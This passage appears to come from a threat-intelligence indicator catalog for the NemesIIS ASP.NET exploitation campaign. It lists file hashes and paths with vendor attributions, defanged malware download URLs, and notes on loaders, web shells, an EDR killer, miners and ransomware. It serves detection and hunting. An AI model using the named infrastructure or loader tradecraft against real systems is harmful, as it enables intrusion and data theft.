- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): ASP file in the Pastebin paste `eEebS72f`, which the batch file in `FvX4YQcs` fetches. Our reading: probably a web shell (not stated).

### `a1174c369eaf1ce23c95e7e2cd4e969da80a55be`

type: sha1 · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nc.ps1` from hxxps://nemesis-relay[.]infraestrutura-dab[.]workers[.]dev/nc.ps1. A different hash from the `nc.ps1` served by the two `coral-86` relays (`9693fdfa…`).

### `a639d5c823d0d1799952d9ac19dc17155785e56d`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `healthcheck.exe` from hxxp://117.238.234[.]161/healthcheck.exe.

### `a6fb3861a7963dd8c8b4bf9c77d1a34786bae6b5`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `v8agent.exe` from hxxps://179.43.175[.]22[.]nip[.]io/dl/v8agent.exe, "Seen in telemetry as v8agent.exe"; the payload of Field Effect's Variant E (one server).

### `ab6d73d1e164515e1edd371380bb06004a881dba`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `winmm.dll` that is side-loaded by `zoom.exe` and decrypts `config_oegzvp.tmp` from `avkiller_2d.zip` (Field Effect's Variant E (one server)).

### `ace4e50f501cc93ad8dde87ebf22e7d7cc5b6db8`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: webshell; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `iis_webshell.aspx` from a public GitHub web shell repository (heker-pro/list-webshell). A public web shell: a match means the tool, not one actor.

### `af6d4b325ef935926ea383aaa89f1a3a72944138`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `FujimiHelper.exe` from hxxps://45-207-225-224[.]sslip[.]io:7443/dl/fd865e6bc841d84437b1/FujimiHelper.exe.

### `af94eefb39f060d4a2ebda4de9d52c486716f118`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `i.ps1` from hxxp://130.94.109[.]54/i.ps1, referenced by `x.ps1`.

### `afd1e47cff9453aa83f66e3f2024184a72aac739`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `x.ps1` from hxxp://149.104.83[.]63/x.ps1.

### `b23f94ffcfc7f4b28b73f5d422c329d4ea1c705f`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `svchoost.exe` from hxxp://151.243.18[.]14:8000/svchoost.exe.

### `b904104a5df80621e7d69f3c96ece5868e3c99d8`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: loader; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `sspicli.dll` from hxxp://208.123.119[.]125:54346/sspicli.dll; 206.206.125[.]75, 46.30.188[.]173, einsteineducationecosystem[.]com and fusioneconomynow[.]com are listed as "found in" it (Sophos does not say by whom). `sspicli.dll` is also a Windows DLL name (our note: possibly DLL side-loading).

### `bfd862d5b67680cebcc3fab4cc71ca108da7dc86`

type: sha1 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "From attack chain originating with avkiller_2d.zip; related to EDR killer" (Field Effect's Variant E (one server)).

### `c0408da553d905857ac4f559b0438b99316f1bda`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `GodPotato-NET4.exe` from hxxp://130.94.92[.]168:18080/GodPotato-NET4.exe. The public GodPotato tool: a match means the tool, not NemesIIS.

### `cd6ef8714ebe24b030718dbf8a3837ddfd0c14f2`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `SdMon.exe` from hxxp://198.104.107[.]142:8000/SdMon.exe.

### `ce819c4f0d2ee854965e936143d2fa1f33c01dd2`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `NtApiDotNet.dll` from the public potato-exploits GitHub repository (SweetPotato). A public tool: a match means the tool, not NemesIIS.

### `d1cf1de725d76e44fa13108dfdc17834948ec6f4`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: webshell; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nx.aspx`, "related to" the GitHub account Nxploited. Our reading: a web shell from a public exploit repository, so a match may mean the public tool, not one actor.

### `db48fa89f35e46ca5652f93056c88c6b1462d8a7`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `SweetPotato.exe` from the public potato-exploits GitHub repository. A public tool: a match means the tool, not NemesIIS.

### `dbb03a83914bd45d2614bfbe3f6601d53876a6fb`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `a8f3c2.txt` from hxxp://103.163.66[.]187/static/a8f3c2.txt.

### `dc7354f29d4c16dd1311f0fe6cca734d297c321b`

type: sha1 · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): SHA-1 of `sihosts.exe` (Field Effect spells it in upper case).

### `e1f1c6fb60d0270a1b08c368233049b39eff4760`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: webshell; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `nmx.aspx` (web shell).

### `e4df7b41f31413d6c813e3cf05910cf39bab1c1e`

type: sha1 · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): second stage (a Python file) from `1.ps1` (`2dcf95bc…`), with build ID `aa3e9988-5b7b-4f72-89ee-ae797b369ba1`, an Ethereum contract and an ETH wallet in the note.; ALSO-LINKED: C-02 low — a Python second stage that carries an Ethereum contract and wallet, like the EtherHiding Python backdoor Huntress describes (technique only; Huntress publishes no contract or hash)

### `e6e5165df6924016e383341840698cc14d07d795`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `extract64.exe` from hxxps://ultimatesoft[.]net/extract64.exe, also seen as `wsslogon.exe`; the CSV lists three hashes for this URL.

### `ed639ed404d19b7aa9ed4e1c296642a6266f9922`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `hh.exe` from hxxp://132.243.175[.]146/hh.exe.

### `ed719020d35f10c433b17414aee4bc218a398c56`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "Decrypted ps1" from `d.bin` (`53529c98…`); embeds the JSON configuration pointing at hxxp://64.83.17[.]253:8080/updates/check.

### `f1f6b8a4e02dda1a5e240aea3ef327a323c33bea`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `dpapimig.exe` from hxxps://ultimatesoft[.]net/dpapimig.exe.

### `f335557e969e8685d8bced0451c6f2c330223128`

type: sha1 · ⚠ Do not block

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "meshagents" from the hxxps://www[.]intranetntplc[.]com/meshagents URLs. Our note: the MeshCentral agent, legitimate open-source remote-management software; whether this build carries the attacker's server settings is not stated.

### `fd9d2cffcccd01e9321154d1474a23d1bd58f438`

type: sha1

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): `c2py-v5.22.zip`, downloaded and installed by `install_user.ps1` from hxxp://64.120.92[.]37/py2bd/c2py-v5.22.zip.

### `ffa12db770ef4887ce6e2069b7556a895af40c28`

type: sha1 · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): `FinalNimAgent.exe` from hxxp://132.243.175[.]158:8008/FinalNimAgent.exe. Huntress lists SHA-256 `7ae476e5…` for the file at the same URL; the hash types differ, so the two cannot be compared.

## md5

### `2c112fa0eb1163d2e7cec6965aff9539`

type: md5 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: payload; first-hand, confidence high; Huntress (sample analysis): MD5 of `payload.dat`, the ransomware bundle the SOC pulled from an incident.; first seen 2026-12-12

### `46c4c75c8187157b3ba1fdfa649a0ed0`

type: md5 · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: loader; first-hand, confidence high; Rapid7 (sample analysis): hash of `Wmdrb`, the obfuscated PowerShell loader fetched from hxxp://38.33.137[.]165:30858/Wmdrb, which runs a shellcode runner that injects the C-09 Cobalt Strike beacon.

### `616655b9a3f6735e58eaa828ef63c94f`

type: md5 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: encryptor; first-hand, confidence high; Huntress (sample analysis): MD5 of the decrypted encryptor DLL `FileEncryptor20.dll`.; first seen 2026-12-12

### `a58efa10bd5e0f7e755f1818079bb711`

type: md5 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress (sample analysis): MD5 of `project.xml`, the MSBuild inline-task loader.; first seen 2026-12-12

## file_path

### `%APPDATA%\Microsoft\Windows\zzWsLgp`

type: file_path · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence high; Acronis (script analysis; IOC table "persistence folder"): folder the infostealer copies itself to; the Run value `suFvKXWtWck` starts it.

### `%APPDATA%\zoom.exe`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: loader, persistence; first-hand, confidence medium; Acronis (sample analysis; Hunting): where the `WINMM.dll` loader copies `zoom.exe`, with `WINMM.dll` and `config_oegzvp.tmp` beside it, and what its two scheduled tasks point to; Acronis advises hunting `schtasks.exe` creating tasks whose action points here.

### `%Startup%\MicrosoftEdgeUpdate.cmd`

type: file_path · clusters: [C-02](clusters/C-02-etherhiding-python-backdoor.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: persistence; first-hand, confidence high; Huntress (victim telemetry): Startup-folder persistence of the EtherHiding Python backdoor; `%Startup%` is Huntress's placeholder for the Startup folder.

### `%TEMP%\EdgeComponentStaging\`

type: file_path · clusters: [C-02](clusters/C-02-etherhiding-python-backdoor.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: staging_path; first-hand, confidence high; Huntress (victim telemetry, more than 100 hosts): folder from which encoded PowerShell, via IEX, launched an embedded Python 3.11.7 interpreter that ran a randomly named script through `pythonw`. The script is a backdoor that reads its C2 address from an Ethereum smart contract (EtherHiding).; VARIANT: `EdgeComponentStaging` (Field Effect via Blackpoint Cyber, folder name only)

### `%TEMP%\W<digits>\`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence medium; Acronis (endpoint telemetry): folder the WinWatchdog installer downloads `avkiller_2d.zip` into before running its `zoom.exe`. Under `w3wp.exe`, `%TEMP%` is `C:\Windows\Temp` or the temp folder in the app pool's profile, so Acronis advises checking both.

### `%TEMP%\W<digits>\zoom.exe`

type: file_path · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): signed `zoom.exe` run hidden from a random folder under the temporary directory so it side-loads the unsigned `WINMM.dll` beside it. Vendor spelling "a W<random number> folder under the temporary directory".

### `%TEMP%\e`

type: file_path · ⚠ Do not block · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence low; Sophos (customer telemetry; report text): error file of the payload commands (vendor spelling `%temp%\e` in Figure 3, image-read). A one-letter name in the temporary folder, so generic; part of the C-16 activity, left untagged.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: staging_path; first-hand, confidence low; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): second file in the temporary directory that the same read-back code returns. A one-letter name in the temporary folder, so generic.

### `%TEMP%\hdbllhsmkmp-<8hex>.zip`

type: file_path · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (script analysis; IOC table "stolen-data archive"): archive the infostealer packs stolen data into. Vendor spelling `%TEMP%\hdbllhsmkmp-<8 hex>.zip`.

### `%TEMP%\hdbnljaf-<8hex>`

type: file_path · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (script analysis; IOC table "working folder"): the infostealer's working folder. Vendor spelling `%TEMP%\hdbnljaf-<8 hex>`.; VARIANT: `C:\Windows\Temp\hdbnljaf<any>` (Field Effect; files beginning `hdbnljaf` listed 8 seconds after the script started, the same artifact at a different precision, our reading)

### `%TEMP%\kh_ef<any>`

type: file_path · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: staging_path; first-hand, confidence medium; Field Effect (victim telemetry, 2026-12-14; Update 10): error-output file of the renamed output wrapper, `kh_ef` followed by the same identifier as `kh_of`.; first seen 2026-12-14; last seen 2026-12-14

### `%TEMP%\kh_of<any>`

type: file_path · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: staging_path; first-hand, confidence medium; Field Effect (victim telemetry, 2026-12-14; Update 10): standard-output file of the renamed output wrapper, `kh_of` followed by an identifier whose format is not stated (Field Effect: `%TEMP%\kh_of<identifier>`).; first seen 2026-12-14; last seen 2026-12-14; VARIANT: `%TEMP%\o` (Sophos: the earlier output file of the same wrapper)

### `%TEMP%\nemesis_part_<digits>.txt`

type: file_path · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (endpoint telemetry): loot files of the nms collector. Vendor spellings `%TEMP%\nemesis_part_NN.txt` (text) and `nemesis_part_` (IOC table "tool markers").; first seen 2026-12-10

### `%TEMP%\o`

type: file_path · ⚠ Do not block · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence low; Sophos (customer telemetry; report text and Table 1, "Fixed NemesIIS output filename"): output file of the payload commands, ending with `nemesiis-end` (vendor spelling `%temp%\o` in Figure 3, image-read). A one-letter name in the temporary folder, so generic; part of the C-16 activity, left untagged. Field Effect reports the same file for the `NEMESIIS-END` wrapper and C-08.; VARIANT: `%TEMP%\kh_of<any>` (Field Effect, 2026-12-14: the renamed output file of the same wrapper)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence low; Acronis (endpoint telemetry; hunting list): one of the files an app-pool `cmd.exe` redirects output to, with `o_*.txt`, `KB<digits>.tmp` and `nms<digits>.txt`; Acronis names no operator for it. A one-letter name in the temporary folder, so generic.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: staging_path; first-hand, confidence low; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): file in the temporary directory (`System.IO.Path.GetTempPath`) that injected code returns with `WriteFile`; ReversingLabs says the attacker likely first runs a command that writes its output to a temp file, then reads it back with a second exploit request. A one-letter name in the temporary folder, so generic.

### `%TEMP%\s.b64`

type: file_path · clusters: [C-08](clusters/C-08-endnmss-webshell-toolset.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence medium; Field Effect (victim telemetry): Base64 copy of the web shell that `certutil -decode` decodes into the web root and that the command then deletes; Field Effect says a leftover file indicates a web shell write attempt.

### `%windir%\sysnative\werfault.exe`

type: file_path · ⚠ Do not block · ⚠ pattern, not a literal value

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence low; Rapid7 beacon configuration (sample analysis): x64 `SpawnTo` process into which the C-09 beacon injects. A legitimate Windows binary. Rapid7's prose labels it `pawnto_x64`.

### `ASPNET_Cache`

type: file_path · ⚠ Do not block

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: staging_path; first-hand, confidence low; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-13): folder the renamed XMRig miner `iisexpress_worker.exe` ran from. Unit 42 gives no full path and does not say who created the folder; the name could belong to a legitimate application cache (our note).; first seen 2026-12-13

### `App_Start`

type: file_path · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry): IIS subfolder where `_vti_<6hex>.aspx` keyed webshells were placed. A standard or common folder name: match only together with the webshell name.

### `C:\ProgramData\.k-<any>`

type: file_path · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: staging_path; first-hand, confidence medium; Field Effect (victim telemetry; Update 11): folder for the renamed XMRig, named `.k-` followed by the compromised server's own public address and a port number; Field Effect warns that the address is the victim's and must not go into blocklists.; VARIANT: `C:\ProgramData\.k-<any>_443` (Acronis, the same naming with the port 443 spelled out)

### `C:\ProgramData\.k-<any>_443`

type: file_path · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (endpoint telemetry): hidden folder the c05 operator (Acronis clustering confidence: high; ours: medium) deploys XMRig into. Vendor spelling `C:\ProgramData\.k-<victim-ip>_443`, where the middle part is the victim's address.; VARIANT: `C:\ProgramData\.k-<any>` (Field Effect, 156.246.93[.]111 activity: the same naming with the port not spelled out)

### `C:\ProgramData\DeviceHealth_4fa56c1087\project.xml`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader, staging_path; first-hand, confidence high; Huntress SOC (victim telemetry, ransomware incident): MSBuild project that `MSBuild.exe` ran as SYSTEM from scheduled task `D4fa56c1087`; one observed instance of the `DeviceHealth_<10hex>` staging folder.; first seen 2026-12-12

### `C:\ProgramData\DeviceHealth_9ed200e6d1`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: staging_path; first-hand, confidence high; Huntress IOC table (Update #8 entries; vantage not stated): payload directory holding `payload.dat`, `project.xml` and `task.xml` (vendor spelling `C:\ProgramData\DeviceHealth_9ed200e6d1\{payload.dat,project.xml,task.xml}`). Per Huntress's sample analysis the loader deletes these files and the folder after use.; first seen 2026-12-12

### `C:\ProgramData\DeviceHealth_<10hex>`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): Sorry ransomware loader folder holding `project.xml`, `payload.dat` and `task.xml`.

### `C:\ProgramData\DeviceHealth_<10hex>\payload.dat`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): encrypted payload file of the Sorry loader.

### `C:\ProgramData\DeviceHealth_<10hex>\project.xml`

type: file_path · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader, staging_path; first-hand, confidence high; Huntress (victim telemetry and sample analysis): MSBuild project run by the scheduled task, a `CodeTaskFactory` inline task that AES-256-decrypts a .NET DLL and loads it with `Assembly.Load`, so the DLL stays off disk. Vendor spelling `C:\ProgramData\DeviceHealth_[10 hex characters]\project.xml`.; first seen 2026-12-12; VARIANT: the IOC table says the contents of the on-disk `project.xml` were not recovered, while Update #8 analyses a copy unpacked from `payload.dat` (SHA-256 f0b037e52231c4e83a0eedac7662ff5dd968239dd24732b560eaecc45f0cc4bd), Huntress; likely reason: the loader deletes the on-disk file (anti-forensics); VARIANT: Lupovis, relaying r3nzsec, spells the same file `C:\ProgramData\DeviceHealth_<any>\project.xml` (vendor `DeviceHealth_*`); different precision, not a different artifact
